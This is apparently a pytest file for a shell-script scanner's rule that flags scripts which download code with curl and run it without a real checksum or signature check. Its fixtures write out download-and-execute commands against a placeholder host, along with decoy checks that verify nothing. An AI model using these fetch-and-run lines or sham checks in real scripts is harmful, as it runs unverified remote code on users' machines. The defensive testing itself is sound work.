"""ST-SHELL-PIPE-EXEC: a download that is saved, checked and then started is what the rule asks for;
a checksum word in a comment or a check whose failure changes nothing is not a check.

FIXTURE ONLY - synthetic detection test samples, not real malware. All text is inert."""

from __future__ import annotations

import time

import pytest

from skilltotal.engine import analyze_directory
from skilltotal.models import Component

RULE = "ST-SHELL-PIPE-EXEC"
GET = "curl -fsSL -o /tmp/i.sh https://get.example.invalid/i.sh\n"
RUN = "\nsh /tmp/i.sh\n"


def _hits(tmp_path, body: str, head: str = "#!/bin/sh\n", name: str = "setup.sh") -> bool:
    (tmp_path / name).write_text(
        head + "# FIXTURE ONLY - synthetic detection test sample, not real malware\n" + body,
        encoding="utf-8", newline="\n")
    report = analyze_directory(tmp_path, Component(name="x", type="project", source="x"))
    return RULE in {f.id for f in report.findings}


@pytest.mark.parametrize("check", [
    'echo "$SUM  /tmp/i.sh" | sha256sum -c - || exit 1',
    'echo "$SUM  /tmp/i.sh" | shasum -a 256 -c || { echo "bad checksum"; exit 1; }',
    'if ! echo "$SUM  /tmp/i.sh" | sha256sum --check --status; then exit 1; fi',
    '[ "$(sha256sum /tmp/i.sh | cut -d" " -f1)" = "$SUM" ] || exit 1',
    'got=$(sha256sum /tmp/i.sh | cut -d" " -f1)\nif [ "$got" != "$SUM" ]; then\n  exit 1\nfi',
    'got="$(openssl dgst -sha256 -r /tmp/i.sh)"\n[ "${got%% *}" = "$SUM" ] || die "bad checksum"',
    "gpg --verify /tmp/i.sh.asc /tmp/i.sh || exit 1",
    "cosign verify-blob --key k.pub --signature s /tmp/i.sh || exit 1",
])
def test_a_checked_script_is_silent(tmp_path, check):
    assert not _hits(tmp_path, GET + check + RUN)


def test_a_failed_command_ends_a_script_with_errexit(tmp_path):
    check = 'echo "$SUM  /tmp/i.sh" \\\n  | sha256sum -c -'
    for i, head in enumerate(("#!/bin/sh\nset -eu\n", "#!/bin/bash -e\n",
                              "#!/bin/bash\nset -o errexit\n")):
        (tmp_path / str(i)).mkdir()
        assert not _hits(tmp_path / str(i), GET + check + RUN, head)


@pytest.mark.parametrize("decoy", [
    "# verified with sha256sum -c",
    "chmod +x /tmp/i.sh  # sha256sum -c sums.txt || exit 1",
    'echo "checking sha256sum -c ... ok"',
    'echo "ok | sha256sum -c - || exit 1"',
    "sha256sum /tmp/i.sh",
    "sha256sum --version || exit 1",
    "sum=$(sha256sum /tmp/i.sh)\necho $sum || exit 1",
    '[ "$(sha256sum /etc/hostname)" = "$SUM" ] || exit 1',
    'echo "$SUM  /etc/hostname" | sha256sum -c - || exit 1',
    'echo "$SUM  /tmp/i.sh" | sha256sum -c - || true',
    'echo "$SUM  /tmp/i.sh" | sha256sum -c - || echo "mismatch"',
    'echo "$SUM  /tmp/i.sh" | sha256sum -c -',  # no `set -e`: the script goes on
    "cosign version || exit 1",
])
def test_a_decoy_check_stays_flagged(tmp_path, decoy):
    assert _hits(tmp_path, GET + decoy + RUN)


def test_a_check_of_the_download_replaced_afterwards_stays_flagged(tmp_path):
    check = 'echo "$SUM  /tmp/i.sh" | sha256sum -c - || exit 1\n'
    assert _hits(tmp_path, GET + check + GET + RUN)


def test_many_downloads_and_checks_are_read_in_bounded_time(tmp_path):
    from skilltotal.file_index import FileIndex, IndexedFile
    from skilltotal.scanners.shell_script import ShellScriptScanner
    unit = "curl -o /tmp/f{0} https://h.example.invalid/f\nsha256sum /tmp/f{0}\n/tmp/f{0}\n"
    text = "#!/bin/sh\n" + "".join(unit.format(i) for i in range(2000))
    f = IndexedFile(path=tmp_path / "s.sh", relpath="s.sh", text=text,
                    _line_starts=FileIndex._compute_line_starts(text))
    rule = next(r for r in ShellScriptScanner.rules if r.id == RULE)
    started = time.process_time()
    assert ShellScriptScanner._spans(f, rule)
    assert time.process_time() - started < 15
